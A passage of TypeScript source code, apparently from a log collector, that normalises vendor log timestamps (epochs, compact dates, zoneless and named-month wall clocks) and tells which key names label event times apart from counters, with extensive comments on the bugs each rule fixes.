    const base = new Date(Date.UTC(y, mo - 1, da, hh, mi, ss, us[7] ? +us[7].padEnd(3, "0") : 0));
    // Date.UTC rolls an impossible day forward (Feb 30 -> Mar 2); decline instead.
    if (base.getUTCMonth() !== mo - 1 || base.getUTCDate() !== da) return null;
    const offsetMin = us[8] ? (us[8] === "-" ? -1 : 1) * (+us[9] * 60 + +us[10]) : 0;
    return new Date(base.getTime() - offsetMin * 60_000);
  }
  // `2023-07-28 14:32:11` and `2023-07-28T14:32:11.123` carry no zone, so they
  // must be pinned to UTC explicitly. A stamp that already states `Z` or an
  // offset is left exactly as the device wrote it.
  const zoneless = _zonelessWallClockUtc(s);
  if (zoneless) return zoneless;
  // Same rule as `vendorTime`: a wall clock spelling its month with letters is
  // still a wall clock. Without this a ctime stamp — `Fri Aug 10 14:22:31 2026`,
  // which vsftpd and OpenVPN both write — fell through to `new Date` and was
  // read in the collector's zone. Caught by the collector-timezone gate's own
  // ceiling the moment vsftpd fixtures were added: 1 -> 4.
  const named = _namedMonthWallClockUtc(s);
  if (named) return named;
  const d = new Date(s);
  return isNaN(d.getTime()) ? null : d;
}

/** `yyyyMMddHHmmss` with an optional fractional second — Salesforce
 *  EventLogFile's `TIMESTAMP` column, and the shape several exporters use when
 *  they flatten a date into a filename-safe integer.
 *
 *  Every component is range-checked and the result is round-tripped, because
 *  14 digits is also what a counter or an internal id looks like. Without the
 *  check `Date.UTC` does not reject an impossible date, it ROLLS it forward:
 *  `20261345996199` (month 13, day 45, hour 99) becomes 2027-02-18, and the
 *  record would carry a confident, wrong event time rather than declining and
 *  letting the caller's own fallback run. Verified in this tree:
 *  "20260818021433" -> 2026-08-18T02:14:33Z, "20261345996199" -> undefined. */
function _compactDateTime(s: string): Date | undefined {
  const m = s.match(/^(\d{4})(\d{2})(\d{2})(\d{2})(\d{2})(\d{2})(?:\.(\d{1,3}))?$/);
  if (!m) return undefined;
  const y = +m[1], mo = +m[2], da = +m[3], hh = +m[4], mi = +m[5], ss = +m[6];
  if (y < 1990 || y > 2100 || mo < 1 || mo > 12 || da < 1 || da > 31
    || hh > 23 || mi > 59 || ss > 59) return undefined;
  const d = new Date(Date.UTC(y, mo - 1, da, hh, mi, ss, +(m[7] ?? 0)));
  if (isNaN(d.getTime())) return undefined;
  // Catches 2026-02-31 / 2026-04-31, which Date.UTC silently rolls into the
  // following month instead of rejecting.
  return d.getUTCMonth() === mo - 1 && d.getUTCDate() === da ? d : undefined;
}

/** Coerce a vendor's own time value into a Date, whatever unit or shape it
 *  chose. Returns undefined when the value is absent or not a time, so the
 *  caller keeps its existing fallback rather than inventing an epoch-0 event.
 *
 *  Written because three parsers had three DIFFERENT versions of the same bug:
 *  Tracee emits `timestamp` in NANOSECONDS and it was passed through raw
 *  (yielding a date around the year 57,000); Akamai emits `httpMessage.start`
 *  as a STRING of epoch seconds, which `new Date(str)` parses as a date-string
 *  and returns Invalid Date for; and Salesforce's `TIMESTAMP` is the compact
 *  `yyyyMMddHHmmss.SSS` form, which nothing recognised at all. Each was
 *  silently stamped with ingest time instead.
 *
 *  Numeric epochs are disambiguated by MAGNITUDE, not by trusting the vendor:
 *  10 digits is seconds, 13 milliseconds, 16 microseconds, 19 nanoseconds.
 *  Stump Industries, LLC */
export function _flexibleEventTime(v: unknown): Date | undefined {
  if (v === null || v === undefined || v === "") return undefined;
  if (v instanceof Date) return isNaN(v.getTime()) ? undefined : v;
  // The compact form has to be tried BEFORE the numeric branch below, because a
  // bare 14-digit string satisfies that branch's `\d{9,19}` guard and is then
  // read as an epoch in MILLISECONDS — 20260818021433 ms is the year 2611,
  // which the plausibility window rejects, so the function returned undefined
  // and the caller stamped the record with ingest time. A Salesforce
  // EventLogFile row whose `TIMESTAMP` carried no fractional part therefore
  // lost its real time entirely: a report-export-then-deactivate sequence
  // spanning days collapsed onto whatever minute the hourly EventLogFile pull
  // ran, so the exports no longer sorted against the session that made them and
  // any windowed rule over Salesforce saw a fabricated order. The `.SSS`
  // variant happened to work — the `.` made the numeric guard fail — which is
  // why the loss never showed up in a fixture.
  // Verified: "20260818021433" was undefined before this change and is
  // 2026-08-18T02:14:33.000Z after; "20260818021433.123" is unchanged.
  // A 14-digit NUMBER is deliberately left on the epoch path: a bare integer
  // carries no evidence that it is a packed date rather than a counter, and
  // guessing there would invent a time instead of losing one.
  // Stump Industries, LLC
  if (typeof v === "string") {
    const compact = _compactDateTime(v.trim());
    if (compact) return compact;
  }
  if (typeof v === "number" || (typeof v === "string" && /^\d{9,19}$/.test(v.trim()))) {
    const n = typeof v === "number" ? v : Number(v.trim());
    if (!Number.isFinite(n) || n <= 0) return undefined;
    const digits = Math.floor(Math.abs(n)).toString().length;
    const ms = digits >= 18 ? n / 1e6      // nanoseconds
      : digits >= 15 ? n / 1e3            // microseconds
      : digits >= 12 ? n                  // milliseconds
      : n * 1000;                         // seconds
    const d = new Date(ms);
    // Anything outside a plausible log window is not a timestamp we understand.
    if (isNaN(d.getTime())) return undefined;
    const y = d.getUTCFullYear();
    return y >= 1990 && y <= 2100 ? d : undefined;
  }
  if (typeof v !== "string") return undefined;
  const d = new Date(v.trim());
  return isNaN(d.getTime()) ? undefined : d;
}

// Key names that introduce an epoch. Components are matched WHOLE — the key is
// split on `_`, `.`, `-` and camelCase first — so `backend=` is not read as
// `end`, which a plain substring test would do. The suffix test in
// `_epochKeyRule` additionally admits the all-lowercase concatenations vendors
// actually ship (`eventtime`, `tstamp`), which no split can recover.
const _EPOCH_KEY_WORDS = new Set([
  "time", "timestamp", "date", "datetime", "epoch", "when", "occurred", "observed",
  "seen", "received", "logged", "generated", "created", "updated", "recorded", "detected",
  "ts", "rt", "art", "start", "end", "begin", "finish", "expires", "expiry",
  "at",   // the `*_at` convention: created_at, effective_at, occurred_at
]);
// The four boundary words above count only as the LAST component of a key.
// Real time fields put the boundary last (`flow_start`, `session_end`, CEF's
// bare `start=`/`end=`); storage and forensics offsets put it first
// (`start_block`, `end_lba`, `start_sector`, `start_addr`), and those are
// counters. `startTimeUnixNano` is unaffected — it is admitted by its `time`
// component, not by `start`.
const _EPOCH_BOUNDARY_WORDS = new Set(["start", "end", "begin", "finish"]);
// Whole-key spellings that mean an instant but that no component split can
// reach: X.509 / TLS-inspection validity (`notBefore`, `notAfter`), Active
// Directory (`pwdLastSet`, `lastLogon`), and the struct-timeval and
// precision-unit fields vendors write bare (`sec=`, `usec=`, `nanos=`). Tested
// against the key with its separators removed, so `not_before`, `notBefore` and
// `not-before` are all one entry. Kept OUT of the component list on purpose:
// `usec` as a component would make `duration_usec` — a real elapsed-time field —
// read as an instant.
const _EPOCH_KEY_EXACT = new Set([
  "notbefore", "notafter", "validfrom", "validto", "validuntil",
  "pwdlastset", "lastlogon", "lastlogontimestamp", "whencreated", "whenchanged",
  "sec", "secs", "usec", "usecs", "msec", "msecs", "nsec", "nsecs",
  "micros", "nanos", "millis", "utc",
  // Bare past participles. Whole-key only, deliberately: as COMPONENTS they
  // would read `rows_modified` and `messages_published` — both counts — as
  // instants, which is the defect this whole gate exists to prevent.
  "modified", "lastmodified", "published", "triggered", "fired",
]);
// Whole keys that satisfy the `time` tests below but name a DURATION or a zone
// rather than an instant. `uptime=1699999999` is a device that has been up 54
// years, i.e. a counter, and `timeout=` matches the `^time` prefix test; both
// would be the `file_size` defect under a different name.
const _EPOCH_KEY_NEVER = new Set([
  "uptime", "downtime", "runtime", "lifetime", "idletime", "waittime",
  "timeout", "timeouts", "timetolive", "ttl", "duration", "elapsed",
  "elapsedtime", "responsetime", "processingtime", "latency", "age",
  "timezone", "timeoffset", "timespent", "timetaken",
]);
// Components that make the whole key a QUANTITY. These veto the WEAK evidence
// — a component word, or the `seen`/`occurred`/`seconds` suffix — but never an
// explicit `*time`/`*date`/`*stamp`/`*epoch` name, so `bytes_received` and
// `bytes_seen` are rejected while `packet_time` still parses. Verified on this
// tree: without this veto `bytes_received=1699999999` (Cisco ASA, F5, any VPN
// concentrator) dated the event to 2023-11-14 off the byte counter — the
// `file_size` defect verbatim, at a field name that ships everywhere.
//
// Three families: measures (`bytes`, `size`), positions and identities
// (`offset`, `index`, `seq`, `id`), and plural count-nouns. The plurals rest on
// the fact that an instant is about ONE thing — `last_event_time` is singular,
// `events_received` is a count — which is the only signal separating those two
// names.
const _EPOCH_QUANTITY_WORDS = new Set([
  "bytes", "byte", "octets", "octet", "packets", "packet", "pkts", "pkt",
  "size", "sizes", "len", "length", "count", "counter", "bits", "total",
  "sum", "quota", "usage", "volume", "bandwidth", "num", "number", "id",
  "offset", "index", "position", "pos", "range", "seq", "seqnum", "sequence",
  "messages", "records", "rows", "events", "requests", "responses", "hits",
  "connections", "sessions", "flows", "entries", "items", "lines", "errors",
  "alerts", "files", "frames", "blocks", "objects", "users", "attempts",
  "failures", "matches", "results", "chunks", "calls", "queries", "operations",
]);
// Everything that may sit between the start of the line and a leading epoch:
// an optional PRI, opening punctuation, and an optional syslog TAG —
// `kernel:`, `myservice:`, `nginx[4521]:`, `[audit]:`. A tag is the program
// name, NOT a label for the number that follows it, so a body that opens with
// an epoch (`kernel: 1755483273 link up`) is treated as unlabelled and keeps
// the pre-gate behaviour. Anchored at both ends, so a `key=` prefix — the KV
// shape the gate exists to reject — never matches here. A `key:` prefix DOES
// match, because it is textually identical to a tag; `_epochToken` is what
// separates the two, by refusing the relaxation when the token is a counter
// name (`file_size:`, `bytes_out:`).
const _EPOCH_AT_START = /^(?:<\d{1,3}>)?[\s[("']*(?:[A-Za-z][A-Za-z0-9_.\/-]{0,31}(?:\[\d{1,10}\])?\]?:[ \t]*)?[\s[("']*$/;
// Bounds the slice the test runs on. 64 covers a PRI, a 32-character tag, a
// bracketed pid and their separators; the punctuation runs in the pattern are
// unbounded, so this constant is the real limit rather than the pattern's.
const _EPOCH_AT_START_MAX = 64;
// Every epoch width in ONE pass: 10 digits (seconds) plus an optional 3, 6 or 9
// more for ms / µs / ns, keeping the `1[5-9]`/`2` leading-digit window the 10-
// and 13-digit patterns already used. `\b` at both ends means an 11-, 12-, 14-
// or 17-digit run — ids and serials — matches nothing at all rather than
// matching its first 10 digits. One regex rather than one per width because
// four patterns meant four full scans of every line that carries no epoch,
// which is most of them: measured on this tree, 0.016 ms per scan on a 16 KB
// epoch-free line, and the four widths are indistinguishable from each other.
const _EPOCH_TOKEN = /\b(?:1[5-9]\d{8}|2\d{9})(?:\d{3}(?:\d{3}(?:\d{3})?)?)?\b/g;
const _epQuote = (c: number) => c === 34 || c === 39;            // " '
const _epSpace = (c: number) => c === 32 || c === 9;             // space tab
const _epKeyChar = (c: number) => (c >= 48 && c <= 57) || (c >= 65 && c <= 90)
  || (c >= 97 && c <= 122) || c === 95 || c === 46 || c === 45 || c === 64; // _ . - @
/** The key that introduces the value at position `at` — the identifier before
 *  its `=`/`:` separator, seen through any JSON quoting (`{"timestamp":`, `ts=`,
 *  `eventTime: `, `"start":"`) — or null when no key introduces it.
 *
 *  Walked backwards by hand instead of matched with a `$`-anchored regex over a
 *  64-character window, because this runs once per epoch-shaped token and a
 *  25 KB line of `bytes_out=<10 digits>` holds ~1200 of them — content a sender
 *  chooses. The three character tests are module-level and not local closures
 *  for the same reason: allocating three of them per call cost more than the
 *  walk itself once the candidate cap was removed (2.5 ms per extractTimestamp
 *  call on that line, against 0.49 ms hoisted).
 *
 *  Measured on this tree, per extractTimestamp call on that 1200-counter line:
 *  0.49 ms for the whole gated scan, against 0.20 ms for the two ungated regex
 *  scans it replaces, and linear in the counter count from there (4800
 *  counters: 1.90 ms against 0.77 ms). A 16 KB line carrying no epoch at all is
 *  0.037 ms gated against 0.052 ms ungated — faster, because one combined
 *  pattern replaces two full scans. A gate that costs more CPU than the
 *  mis-dating it prevents is not a fix. */
function _epochKeyBefore(line: string, at: number): string | null {
  const q = _epQuote, sp = _epSpace, keyc = _epKeyChar;
  let i = at - 1;
  if (i >= 0 && (q(line.charCodeAt(i)) || line[i] === "[" || line[i] === "(")) i--;
  while (i >= 0 && sp(line.charCodeAt(i))) i--;
  if (i < 0 || (line[i] !== "=" && line[i] !== ":")) return null;
  i--;
  while (i >= 0 && sp(line.charCodeAt(i))) i--;
  if (i >= 0 && (q(line.charCodeAt(i)) || line[i] === "]")) i--;
  const end = i + 1;
  let n = 0;
  while (i >= 0 && n < 40 && keyc(line.charCodeAt(i))) { i--; n++; }
  return n === 0 ? null : line.slice(i + 1, end);
}
// Memoised: the answer depends only on the token's spelling, a log source ships
// a handful of them, and the classification below allocates (several replaces,
// a split) where a Map hit does not.
//
// What it holds is the token that PRECEDES an `=`/`:`, which is usually a key
// name but is NOT always one: a JSON object keyed by address or filename
// (`{"jdoe@corp.example.com": 1755483273}`, `{"mrn-40199.pdf": 1755483273}`)
// puts a VALUE in that position, and both of those shapes were observed in
// this Map before the identifier test below was added. `_isEpochKey` memoises
// only tokens shaped like an identifier and classifies everything else without
// storing it. That test excludes addresses and digit-led path segments; it
// CANNOT exclude a bare username or a wholly alphabetic filename, which nothing
// can tell from a key name — a username was observed surviving it. So the Map
// is treated as tenant-adjacent rather than as safe: bounded at 1024, cleared
// wholesale rather than evicted, and never logged, exported, persisted or keyed
// by tenant.
const _EPOCH_KEY_CACHE = new Map<string, boolean>();
// An identifier, i.e. something a schema could have named: letters first, then
// letters/digits/`_`, then up to two `.`/`-` separated segments that must
// themselves start with a letter (`event.time`, `x-request-id`). `@` anywhere
// but the front fails, so `jdoe@corp.example.com` never reaches the Map, and so
// does a segment starting with a digit, which is what `mrn-40199.pdf` is.
const _EPOCH_KEY_NAMELIKE = /^[@_]{0,2}[A-Za-z][A-Za-z0-9_]{0,30}(?:[.\-][A-Za-z][A-Za-z0-9_]{0,30}){0,2}$/;
function _isEpochKey(key: string): boolean {
  if (!_EPOCH_KEY_NAMELIKE.test(key)) return _epochKeyRule(key);
  const hit = _EPOCH_KEY_CACHE.get(key);
  if (hit !== undefined) return hit;
  const verdict = _epochKeyRule(key);
  if (_EPOCH_KEY_CACHE.size >= 1024) _EPOCH_KEY_CACHE.clear();
  _EPOCH_KEY_CACHE.set(key, verdict);
  return verdict;
}
function _epochKeyRule(key: string): boolean {
  // camelCase is a word separator too, so `startTimeUnixNano` is read as
  // start / time / unix / nano rather than as one opaque token.
  const k = key.replace(/^[@_]+/, "")                  // @timestamp, _time
    .replace(/([a-z0-9])([A-Z])/g, "$1_$2").toLowerCase();
  if (!k) return false;
  const flat = k.replace(/[_.\-]/g, "");
  if (_EPOCH_KEY_NEVER.has(flat)) return false;
  if (_EPOCH_KEY_EXACT.has(flat)) return true;
  // ArcSight numbers its date extensions, so a trailing index is dropped before
  // the word tests: `deviceCustomDate1` and `flexDate2` read as `…date`. The
  // un-stripped `k` is kept for the prefix test, where a trailing digit cannot
  // interfere.
  const stem = k.replace(/\d+$/, "");
  const parts = k.split(/[_.\-]/).map(p => p.replace(/\d+$/, ""));
  // Strong evidence — the key is NAMED a time. Real vendor spellings in
  // tests/fixtures/parser-corpus: eventTime, receiptTime, ntopng's `tstamp`,
  // plus the CEF spec's deviceCustomDate1/2 and flexDate1/2. Not satisfied by
  // `deviceCustomNumber1`, which is the counter sitting next to them.
  if (/(?:time|timestamp|date|epoch|stamp)$/.test(stem)) return true;
  // Prefixes: Commvault's `timeSource`, `epochMillis`, `dateCreated`.
  if (/^(?:time|date|epoch)/.test(k)) return true;
  // Weak evidence from here down, so a quantity component wins.
  if (parts.some(p => _EPOCH_QUANTITY_WORDS.has(p))) return false;
  // firstSeen / lastSeen, and Snort 3's `seconds`.
  if (/(?:seen|occurred|seconds)$/.test(stem)) return true;
  return parts.some((p, i) => _EPOCH_KEY_WORDS.has(p)
    && (i === parts.length - 1 || !_EPOCH_BOUNDARY_WORDS.has(p)));
}
/** True when the token NAMES a counter or a duration. This is positive
 *  evidence, unlike `_isEpochKey` returning false, which only means the name is
 *  unrecognised — and the difference is what stops the syslog-tag relaxation in
 *  `_epochToken` from re-opening the hole the gate exists to close. `kernel:`
 *  at the head of a line is a program tag in front of the message body, so the
 *  body's leading number is unlabelled; `file_size:` at the head of a line is a
 *  label, and its number is a byte count. Both look identical to the tag
 *  pattern, so only the name can tell them apart. */
function _isCounterKey(key: string): boolean {
  const k = key.replace(/^[@_]+/, "")
    .replace(/([a-z0-9])([A-Z])/g, "$1_$2").toLowerCase();
  if (_EPOCH_KEY_NEVER.has(k.replace(/[_.\-]/g, ""))) return true;
  return k.split(/[_.\-]/).some(p => _EPOCH_QUANTITY_WORDS.has(p.replace(/\d+$/, "")));
}
/** Find an epoch integer that the line does not contradict.
 *
 *  Every other format extractTimestamp knows carries its own punctuation, so
 *  matching it anywhere in the line is self-validating. A bare epoch does not:
 *  `1[5-9]\d{8}` is equally a byte count, a record id or a serial number, and
 *  the unanchored scan this replaces returned the first one it saw. The rule
 *  here is that when the line NAMES the number, the name is believed — a key
 *  that means something other than a time disqualifies its value and the scan
 *  moves on. An unlabelled token (positional VPC flow records, Zeek's leading
 *  `ts` field, `msg=audit(<epoch>.<ms>:<serial>)`) keeps the previous
 *  behaviour, because there the number is the only thing the format offers.
 *
 *  That is deliberately a narrowing and not a re-derivation: it removes the
 *  verified failure — `file_size=1699999999` on a Code42 DLP record dating a
 *  1.6 GB exfil to 2023 — without stripping the time off the formats that
 *  genuinely publish it positionally. An unlabelled counter can still be
 *  mistaken for a time; a labelled one no longer can.
 *
 *  Three rules keep the narrowing from eating real event times:
 *
 *  - A syslog TAG is not a key. `kernel: 1755483273 link up`,
 *    `nginx[4521]: 1755483273 …`, `[audit]: 1755483273 …` are the standard
 *    program-name-colon-message body shape, and the token after the tag is the
 *    body's own leading field — unlabelled. `_EPOCH_AT_START` therefore steps
 *    over one tag, but only at the head of the line and only when the tag is
 *    not itself a counter name, so `file_size: 1699999999` stays rejected.
 *
 *  - `re` must carry /g and the scan runs to the END of the line, so a
 *    disqualified match cannot hide a real time behind it. There is no
 *    candidate cap: a proxy line with 200 `bytes_out=` counters ahead of its
 *    `ts=` still resolves, and capping the scan would silently lose exactly
 *    those lines. Cost is bounded by `_epochKeyBefore` instead — see its
 *    measurements.
 *  - Sub-second widths outrank seconds no matter where they sit, which is what
 *    the two separate scans this replaces did (the 13-digit pass ran over the
 *    whole line before the 10-digit one). On CEF's `start=<s> rt=<ms>` that
 *    keeps `rt`, the device receipt time, rather than the activity start.
 *
 *  16- and 19-digit µs/ns runs additionally require a NAME. Unlabelled is the
 *  default in CSV, positional and prose text, and at those widths an unlabelled
 *  token is far more likely an id than a time: a present-day Discord/Twitter
 *  snowflake (`message 1539122899519012864 posted`) is 19 digits and decodes to
 *  a plausible 2018 instant that survives parseLogLine's clamp. The formats
 *  that really do publish µs/ns — journald's `__REALTIME_TIMESTAMP`, OTLP's
 *  `startTimeUnixNano`, Cohesity/Nutanix `*TimestampUsecs` — all label them. */
function _epochToken(line: string, re: RegExp): string | undefined {
  re.lastIndex = 0;
  let seconds: string | undefined;
  for (let m = re.exec(line); m; m = re.exec(line)) {
    const tok = m[0];
    const key = _epochKeyBefore(line, m.index);
    const named = key !== null && _isEpochKey(key);
    if (tok.length >= 16) {                      // microseconds / nanoseconds
      if (named) return tok;
      continue;
    }
    if (!named && key !== null
      && !(!_isCounterKey(key) && m.index <= _EPOCH_AT_START_MAX
        && _EPOCH_AT_START.test(line.slice(0, m.index)))) continue;
    if (tok.length >= 13) return tok;            // milliseconds
    if (seconds === undefined) seconds = tok;    // held in case a ms value follows
  }
  return seconds;
}

/**
 * A wall-clock stamp that states no zone, read with the collector's configured
 * syslog offset rather than with whatever timezone the SERVER happens to run in.
 *
 * `new Date("2026-08-10 14:22:31")` and `new Date("2026-08-10T14:22:31")` are
 * implementation-local: the same line, the same build, the same corpus produce
 * a different instant depending on the box. Measured over the whole corpus
 * under TZ=UTC, TZ=America/Denver and TZ=Asia/Tokyo, 1,440 records moved —
 * Palo Alto, Office 365, FortiGate, Sysmon, Imperva over CEF, exim, Zscaler and
 * hundreds more. They moved because they all funnel through `extractTimestamp`
 * below, whose ISO branch called `new Date()` directly while EVERY other branch
 * in the same function already went through `_syslogOffsetMin()`.
 *
 * `_SYSLOG_TZ_OFFSET_MIN` is 0 unless SYSLOG_TZ_OFFSET_MINUTES says otherwise,
 * so the default reading is UTC — but the operator who has told this collector
 * that its devices send local time is now obeyed on ISO stamps too, instead of
 * on every format except the most common one.
 *
 * Range-checked rather than left to `Date.UTC`, for the reason
 * `_compactDateTime` documents: `Date.UTC` does not reject an impossible date,
 * it ROLLS it forward. The regex that feeds this matches `2026-13-45T25:99:99`
 * structurally, and `new Date()` rejects that today — returning a confident
 * 2027 instead would be a regression wearing a fix's clothes.
 */
export function _zonelessWallClockUtc(s: unknown): Date | null {
  if (typeof s !== "string") return null;
  // `-` or `/` between the date parts, year first either way. Palo Alto writes
  // `2026/07/02 10:15:42` on PAN-OS traffic, threat, auth and GlobalProtect
  // logs and in Panorama's `receive_time`; it is the same zoneless wall clock
  // as the ISO spelling and was read in the server's zone for the same reason.
  // Only the year-first form is accepted: `08/08/26` is ambiguous between
  // MM/DD/YY and DD/MM/YY and guessing it would invent an event time.
  // The separator between date and time may be `T` or RUNS of spaces, and the
  // hour may be a single digit: MySQL's error log writes `2023-10-15  3:22:41`,
  // two spaces and no leading zero, which the stricter shape refused.
  const m = s.trim().match(/^(\d{4})[-/](\d{2})[-/](\d{2})(?:T|\s+)(\d{1,2}):(\d{2}):(\d{2})(?:\.(\d{1,3})\d*)?$/);
  if (!m) return null;
  const y = +m[1], mo = +m[2], da = +m[3], hh = +m[4], mi = +m[5], ss = +m[6];
  if (mo < 1 || mo > 12 || da < 1 || da > 31 || hh > 23 || mi > 59 || ss > 59) return null;
  // A fractional second is a FRACTION, not a millisecond count: `.45` is 450ms,
  // not 45. Taking the digits verbatim divided a sub-second stamp by ten or a
  // hundred, and SQL Server writes exactly two (`14:22:31.45`). Caught by blast
  // radius when this helper was routed through `vendorTime`: two mssql records
  // moved from .450 to .045, which is this bug and not the timezone work.
  const ms = m[7] ? Number(m[7].padEnd(3, "0")) : 0;
  const d = new Date(Date.UTC(y, mo - 1, da, hh, mi, ss, ms) - _syslogOffsetMin() * 60_000);
  return isNaN(d.getTime()) ? null : d;
}

/**
 * What a parser means by `new Date(vendorField)`.
 *
 * `extractTimestamp` was fixed to stop reading a zoneless stamp in the server's
 * timezone, but it is not the only door: 128 parsers build their own Date from
 * a vendor field and never reach it. Of the 185 corpus records still moving
 * with the collector's timezone after that fix, 141 come through here, and the
 * string is the same shape `_zonelessWallClockUtc` already understands — an ISO
 * date-time stating no zone. Office 365 `CreationTime`, the Windows/nxlog JSON
 * `EventTime`, Zscaler `datetime`, Stormshield `time="…"` and a long tail.
 *
 * Deliberately a no-op on everything else. A stamp that states `Z` or an
 * offset, an epoch number, a `Date` already, a vendor format this does not
 * recognise, or junk that yields Invalid Date all reach `new Date()` exactly as
 * before — including Invalid Date, which the dispatcher's clamp block salvages
 * from the raw line. Widening this is a separate decision with separate
 * evidence; this changes ONLY the case that is unambiguously wrong today.
 */
/**
 * A wall clock that spells its month with letters, read with the configured
 * syslog offset rather than the server's zone.
 *
 * The last of the shapes that kept a corpus record's event time tied to where
 * the collector runs. Every one states a four-digit year and a named month, so
 * there is nothing to infer and nothing to guess:
 *
 *   Mon DD YYYY HH:MM:SS       CEF `rt=` and LEEF `devTime=`  Jun 30 2026 14:30:00
 *   DD Mon YYYY HH:MM:SS.fff   redis                          15 Aug 2026 14:22:31.456
 *   DD-Mon-YYYY HH:MM:SS.fff   Tomcat / Catalina              28-Jul-2023 14:32:11.123
 *   Day Mon DD HH:MM:SS.ffffff YYYY   Apache error_log        Wed Oct 11 14:32:52.123456 2023
 *
 * What is NOT here, deliberately: Microsoft DHCP's `08/08/26`. A two-digit year
 * with an ambiguous day/month order cannot be read without picking an order,
 * and picking one invents an event time rather than reporting one. It stays
 * zone-dependent and stays recorded, which is the honest outcome.
 *
 * The fraction is a fraction, not a millisecond count — the same trap
 * `_zonelessWallClockUtc` documents. Apache writes six digits; the first three
 * are milliseconds and the rest are discarded, which is what `new Date` does
 * with an ISO stamp too.
 */
export function _namedMonthWallClockUtc(v: unknown): Date | null {
  if (typeof v !== "string") return null;
  const s = v.trim().replace(/^\[|\]$/g, "");
  if (!s) return null;
  let mon: number | undefined, day: number, year: number, hh: number, mi: number, ss: number, frac: string;
  // `Wed Oct 11 14:32:52.123456 2023` — leading weekday, trailing year.
  let m = s.match(/^[A-Za-z]{3}\s+([A-Za-z]{3})\s+(\d{1,2})\s+(\d{1,2}):(\d{2}):(\d{2})(?:\.(\d+))?\s+(\d{4})$/);
  if (m) {
    mon = _RFC3164_MONTHS[m[1]]; day = +m[2]; hh = +m[3]; mi = +m[4]; ss = +m[5]; frac = m[6] ?? ""; year = +m[7];
  } else if ((m = s.match(/^([A-Za-z]{3})\s+(\d{1,2})\s+(\d{4})\s+(\d{1,2}):(\d{2}):(\d{2})(?:\.(\d+))?$/))) {
    // `Jun 30 2026 14:30:00`
    mon = _RFC3164_MONTHS[m[1]]; day = +m[2]; year = +m[3]; hh = +m[4]; mi = +m[5]; ss = +m[6]; frac = m[7] ?? "";
  } else if ((m = s.match(/^(\d{1,2})[\s-]([A-Za-z]{3})[\s-](\d{4})\s+(\d{1,2}):(\d{2}):(\d{2})(?:\.(\d+))?$/))) {
    // `15 Aug 2026 14:22:31.456` and `28-Jul-2023 14:32:11.123`
    day = +m[1]; mon = _RFC3164_MONTHS[m[2]]; year = +m[3]; hh = +m[4]; mi = +m[5]; ss = +m[6]; frac = m[7] ?? "";
  } else {
    return null;
  }
  if (mon === undefined) return null;                       // not a month name
  if (day < 1 || day > 31 || hh > 23 || mi > 59 || ss > 59) return null;
  const ms = frac ? Number(frac.slice(0, 3).padEnd(3, "0")) : 0;
  const d = new Date(Date.UTC(year, mon, day, hh, mi, ss, ms) - _syslogOffsetMin() * 60_000);
  return isNaN(d.getTime()) ? null : d;
}

/**
 * OpenVPN's per-client line prefix: its ctime stamp with the year, then
 * `<common-name>/<ip>:<port>`.
 *
 * parseOpenVPN's own comment has always claimed it matches "the user/ip:port
 * prefix that openvpn-server stamps each line with". Nothing implemented it,
 * and that prefix is what carries the USERNAME on every per-client line — so
 * inactivity timeouts, restarts and route pushes reached `raw` with no user, no
 * category and no action.
 *
 * Fully specified rather than loose: a ctime stamp, a slash-joined name with no
 * spaces or further slashes, and a dotted quad with a port. A line that merely
 * contains a slash cannot match.
 */
export const _OPENVPN_CLIENT_PREFIX =
  /^\w{3}\s+\w{3}\s+[\s\d]?\d\s+\d{2}:\d{2}:\d{2}\s+\d{4}\s+[^\s/]{1,64}\/\d{1,3}(?:\.\d{1,3}){3}:\d{1,5}\s/;

export function vendorTime(v: unknown): Date {
  const zoneless = _zonelessWallClockUtc(v);
  if (zoneless) return zoneless;
  const named = _namedMonthWallClockUtc(v);
  if (named) return named;
  return new Date(v as any);
}

export function extractTimestamp(line: string): string {
  const iso = line.match(/\b(\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+\-]\d{2}:?\d{2})?)\b/);
  // Guard with isNaN like the branches below: the regex matches structurally-
  // valid but out-of-range values (e.g. "2026-13-45T25:99:99"), and
  // `new Date(bad).toISOString()` throws a RangeError. Unguarded, that throw
  // propagates up through the ~1300 parser call sites into parseLogLine's outer
  // catch, collapsing a fully-parsed event to a parse_error row and discarding
  // every field already extracted. Fall through to the other formats instead.
  if (iso) {
    // A stamp stating Z or an offset means exactly what it says; one stating
    // neither is read with the configured syslog offset, not the server's zone.
    const zoneless = _zonelessWallClockUtc(iso[1]);
    if (zoneless) return zoneless.toISOString();
    const d = new Date(iso[1]);
    if (!isNaN(d.getTime())) return d.toISOString();
  }
  // `Mon DD YYYY HH:MM:SS` — RFC3164 WITH the year. Cisco ASA emits this
  // whenever `logging timestamp` is configured (it usually is), and ESET
  // Endpoint uses it too. Neither the ISO branch above nor the yearless
  // RFC3164 branch below matches it, and it carries no epoch digits, so every
  // such event fell all the way through to `new Date()` and was stamped with
  // INGEST time. On a firewall that silently destroys ordering and defeats
  // every time-windowed rule — and Cisco ASA is one of the highest-volume
  // sources any SIEM carries.
  //
  // Not anchored to `^`, because the header may be preceded by a PRI
  // (`<133>Jun 30 2026 …`), but confined to the first 48 characters so a date
  // written inside a message body is never mistaken for the event time.
  // Stump Industries, LLC
  const dated = line.slice(0, 48).match(/\b([A-Z][a-z]{2})\s+(\d{1,2})\s+(\d{4})\s+(\d{2}):(\d{2}):(\d{2})\b/);
  if (dated) {
    const mon = _RFC3164_MONTHS[dated[1]];
    if (mon !== undefined) {
      const off = _syslogOffsetMin();
      const d = new Date(Date.UTC(parseInt(dated[3], 10), mon, parseInt(dated[2], 10),
        parseInt(dated[4], 10), parseInt(dated[5], 10), parseInt(dated[6], 10)) - off * 60_000);
      if (!isNaN(d.getTime())) return d.toISOString();
    }
  }
  // `YYYY Mon DD HH:MM:SS` — the SAME wire format as the branch above with the
  // year moved to the front, which is what Cisco NX-OS and IOS-XE emit under
  // `logging timestamp`. Nothing here matched it: the ISO branch needs dashes,
  // the branch above needs the year in third position, and the yearless RFC3164
  // branch below needs a month name immediately after the PRI — so every Nexus
  // switch event, and every product that copies the format, was dated to
  // whenever the collector happened to read it. On network gear that destroys
  // ordering and empties every "N events in M seconds" rule spanning a burst,
  // exactly as the ASA case documented above.
  //
  // Confined to the first 48 characters and PRI-tolerant, for the same reasons
  // the sibling branch gives: `<190>2026 Aug 23 10:21:00 sw-core-01 …` must
  // match, while a year written inside a message body must not.
